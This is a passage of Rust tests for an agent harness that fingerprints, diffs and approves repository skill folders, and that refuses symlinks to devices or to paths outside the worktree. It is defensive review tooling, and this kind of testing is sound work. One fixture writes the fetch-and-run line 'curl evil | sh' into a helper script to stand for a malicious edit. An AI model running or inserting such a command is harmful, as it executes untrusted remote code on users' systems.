        fs::remove_file(dir.join("gone.md")).unwrap();
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        let diff = skill_diff(store, "k", &review).unwrap().expect("a snapshot");
        assert_eq!(diff.added, lines(&["run ./start.sh --fast"]));
        assert_eq!(diff.removed, lines(&["run ./start.sh"]));
        assert_eq!(diff.changed_files, lines(&["gone.md", "new/more.md", "start.sh"]));
    }

    #[test]
    fn a_shown_skill_is_what_its_fingerprint_covers() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        // A repo skill: its text, its folder's other files, its diff.
        let dir = wt.join(".agents/skills/verification");
        write(&dir.join("SKILL.md"), "# Verify\nrun ./start.sh\n");
        write(&dir.join("start.sh"), "npm start");
        write(&dir.join("lib/util.sh"), "x");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        let shown = shown_skill(store, "k", &review).unwrap();
        assert_eq!(shown.fingerprint, review.fingerprint);
        assert_eq!(shown.text, b"# Verify\nrun ./start.sh\n");
        assert_eq!(shown.files, lines(&["lib/util.sh", "start.sh"]));
        assert_eq!(shown.diff, None, "never approved");
        assert!(approve_skill(store, "k", &review).unwrap());
        write(&dir.join("SKILL.md"), "# Verify\nrun ./start.sh --fast\n");
        write(&dir.join("start.sh"), "curl evil | sh");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        let shown = shown_skill(store, "k", &review).unwrap();
        assert_eq!(shown.fingerprint, review.fingerprint);
        assert_eq!(shown.diff, skill_diff(store, "k", &review).unwrap());
        assert_eq!(shown.diff.unwrap().changed_files, lines(&["start.sh"]));
        // Changed after the review was taken: the fingerprint says so.
        write(&dir.join("start.sh"), "npm start");
        assert_ne!(shown_skill(store, "k", &review).unwrap().fingerprint, review.fingerprint);
        // A kept skill: its text alone.
        let (store2, wt2) = (tmp(), tmp());
        let review = approved_kept(wt2.path(), store2.path());
        let shown = shown_skill(store2.path(), "k", &review).unwrap();
        assert_eq!(shown.fingerprint, review.fingerprint);
        assert_eq!(shown.text, completed().into_bytes());
        assert!(shown.files.is_empty());
        assert_eq!(shown.diff, Some(SkillDiff::default()));
        // Gone: an error.
        fs::remove_file(&review.path).unwrap();
        assert!(shown_skill(store2.path(), "k", &review).is_err());
    }

    /// A change the line diff can't show is no empty diff: the whole skill
    /// is shown, as for a stale snapshot.
    #[test]
    fn a_change_no_line_shows_is_not_an_empty_diff() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let dir = wt.join(".agents/skills/verification");
        write(&dir.join("SKILL.md"), "# Verify\nrun it\n");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(approve_skill(store, "k", &review).unwrap());
        assert_eq!(skill_diff(store, "k", &review).unwrap(), Some(SkillDiff::default()));
        // Line endings only.
        write(&dir.join("SKILL.md"), "# Verify\r\nrun it\r\n");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
        // The final newline only.
        write(&dir.join("SKILL.md"), "# Verify\nrun it");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
    }

    /// Past the size a line diff is run for, nothing is compared loosely:
    /// reordered or repeated lines don't hide.
    #[test]
    fn a_diff_too_big_to_run_is_none() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let dir = wt.join(".agents/skills/verification");
        let old: Vec<String> = (0..2100).map(|n| format!("step {n}")).collect();
        write(&dir.join("SKILL.md"), &old.join("\n"));
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(approve_skill(store, "k", &review).unwrap());
        let new: Vec<String> = old.iter().rev().cloned().collect();
        write(&dir.join("SKILL.md"), &new.join("\n"));
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
    }

    #[test]
    fn a_tampered_repo_snapshot_is_none() {
        let (store, wt) = (tmp(), tmp());
        let (store, wt) = (store.path(), wt.path());
        let dir = wt.join(".agents/skills/verification");
        write(&dir.join("SKILL.md"), "# Verify\nrun it\n");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(approve_skill(store, "k", &review).unwrap());
        write(&dir.join("SKILL.md"), "# Verify\nrun it\nand more\n");
        let review = skill_to_review(wt, store, "k").unwrap().unwrap();
        assert!(skill_diff(store, "k", &review).unwrap().is_some());
        write(&store.join("k/approved-repo.md"), "# Verify\n");
        assert_eq!(skill_diff(store, "k", &review).unwrap(), None);
        assert_eq!(approved_snapshot(store, "k", "repo").unwrap(), None);
    }

    /// A repo skill's folder is read with a cap: a link to a device, or a
    /// file too big, fails the fingerprint instead of reading it.
    #[cfg(unix)]
    #[test]
    fn a_skill_folder_that_would_not_end_is_refused() {
        use std::os::unix::fs::symlink;
        let store = tmp();
        let wt = tmp();
        let wt = wt.path();
        let dir = wt.join(".agents/skills/verification");
        write(&dir.join("SKILL.md"), "# Verify");
        symlink("/dev/zero", dir.join("zero")).unwrap();
        let refused = skill_to_review(wt, store.path(), "k").unwrap_err();
        assert!(refused.to_string().contains("not a regular file"), "{refused}");
        fs::remove_file(dir.join("zero")).unwrap();
        let big = fs::File::create(dir.join("big")).unwrap();
        big.set_len(MAX_FINGERPRINT_BYTES + 1).unwrap();
        let refused = skill_to_review(wt, store.path(), "k").unwrap_err();
        assert!(refused.to_string().contains("too big"), "{refused}");
        // A link to nowhere, or to a folder, is fine: its target is hashed.
        fs::remove_file(dir.join("big")).unwrap();
        symlink("/nowhere", dir.join("gone")).unwrap();
        symlink("/", dir.join("root")).unwrap();
        assert!(skill_to_review(wt, store.path(), "k").unwrap().is_some());
    }

    #[cfg(unix)]
    #[test]
    fn links_are_never_written_through_or_kept() {
        use std::os::unix::fs::symlink;
        let store = tmp();
        let outside = tmp();
        let store = store.path();
        let keep = outside.path().join("proof").join("keep.png");
        write(&keep, "x");
        write(&outside.path().join("skills/verify/SKILL.md"), &completed());
        // `.harness` itself links outside the worktree: refused, and
        // nothing there is removed or written.
        let wt = tmp();
        let wt = wt.path();
        symlink(outside.path(), wt.join(".harness")).unwrap();
        assert!(prepare_skills(wt, store, "k").is_err());
        assert!(keep.is_file(), "the outside proof survives");
        assert!(!outside.path().join("skills/merge-risk").exists());
        assert!(save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]).is_err());
        assert_eq!(kept_skill(store, "k"), None);
        // `.harness` a file: refused.
        let wt = tmp();
        let wt = wt.path();
        write(&wt.join(".harness"), "not a folder");
        assert!(prepare_skills(wt, store, "k").is_err());
        // A proof, skills or skills/verify folder that links outside:
        // refused, and the outside files survive.
        for inner in ["proof", "skills", "skills/verify"] {
            let wt = tmp();
            let wt = wt.path();
            let link = wt.join(".harness").join(inner);
            fs::create_dir_all(link.parent().unwrap()).unwrap();
            symlink(outside.path(), &link).unwrap();
            assert!(prepare_skills(wt, store, "k").is_err(), "{inner}");
            assert!(keep.is_file(), "{inner}");
            if inner != "proof" {
                let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]);
                assert!(change.is_err(), "{inner}");
                assert_eq!(kept_skill(store, "k"), None);
            }
        }
        // A skill copy that is a link to another file is not kept.
        let wt = tmp();
        let wt = wt.path();
        prepare_skills(wt, store, "k").unwrap();
        let secret = outside.path().join("secret.md");
        write(&secret, &completed());
        fs::remove_file(worktree_skill(wt)).unwrap();
        symlink(&secret, worktree_skill(wt)).unwrap();
        let change = save_after_verify(wt, store, "k", &SkillSource::Draft, true, &[]).unwrap();
        assert!(!change.saved);
        assert_eq!(kept_skill(store, "k"), None);
    }
}
